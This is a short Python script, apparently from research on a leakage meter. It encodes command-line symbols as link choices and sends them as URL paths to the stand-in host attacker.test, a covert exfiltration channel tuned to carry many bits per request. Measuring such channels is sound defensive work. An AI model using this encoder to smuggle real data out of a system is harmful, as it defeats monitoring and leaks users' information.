"""An encoder that tries to get the most out of the meter: wide pages, so one choice
carries many bits, and back-to-back requests, so the timing charge stays minimal.

usage: tight.py <tag> <links-per-page> <comma-separated symbols>
"""
import sys, urllib.error, urllib.request

tag, n, symbols = sys.argv[1], int(sys.argv[2]), [int(x) for x in sys.argv[3].split(",")]


def get(path):
    try:
        with urllib.request.urlopen("https://attacker.test" + path, timeout=60) as resp:
            resp.read()
            return resp.status
    except urllib.error.HTTPError as exc:
        return exc.code


out = [get(f"/w/{tag}/0/{n}/0")]
for step, symbol in enumerate(symbols, 1):
    out.append(get(f"/w/{tag}/{step}/{n}/{symbol}"))
print(out)
